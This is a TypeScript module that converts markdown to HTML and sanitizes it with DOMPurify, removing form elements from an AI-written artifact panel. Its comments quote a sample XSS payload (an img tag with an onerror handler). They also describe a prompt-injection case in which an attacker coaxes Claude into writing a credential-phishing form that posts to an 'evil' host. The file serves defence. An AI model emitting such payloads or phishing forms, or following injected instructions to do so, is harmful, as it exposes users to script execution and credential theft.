// Sanitized markdown → HTML. Pulled out so it can be unit-tested without
// pulling in React. The artifact is whatever Claude wrote into the file via
// Edit/Write — that includes any text the team typed in chat that Claude
// echoed into the artifact, so it MUST be sanitized. Without DOMPurify, a
// chat message like `<img src=x onerror=alert(1)>` could be passed into the
// artifact and execute when rendered.

import { marked } from "marked";
// isomorphic-dompurify works in both the browser (uses window) and Node (uses
// jsdom internally) — needed so the tests can verify sanitization without a
// real browser. The browser runtime path is the same DOMPurify under the hood.
import DOMPurify from "isomorphic-dompurify";

// `marked.parse` can return `string | Promise<string>`. We pass `async: false`
// to guarantee the sync overload — keeps the renderer simple and matches the
// React render path which can't await.
//
// FORBID_TAGS pulls form elements out of DOMPurify's default allowlist. The
// artifact panel is an authenticated, host-trusted surface; without this, an
// attacker who coaxes Claude into writing `<form action="https://evil/">…
// <input name="password">` (via prompt injection or a tool result) gets a
// fully styled, in-product credential-phishing form. Markdown has no native
// way to express forms, so legitimate artifacts never lose anything.
const FORBID_TAGS = [
  "form",
  "input",
  "button",
  "textarea",
  "select",
  "option",
  "fieldset",
  "label",
];

export function renderMarkdown(source: string): string {
  if (source.length === 0) return "";
  const raw = marked.parse(source, { async: false }) as string;
  return DOMPurify.sanitize(raw, { FORBID_TAGS });
}

// Same shape, exported separately for tests that want to verify the unsanitized
// output of marked is what we think it is. Production code should call
// renderMarkdown which sanitizes.
export function renderMarkdownUnsafe(source: string): string {
  if (source.length === 0) return "";
  return marked.parse(source, { async: false }) as string;
}
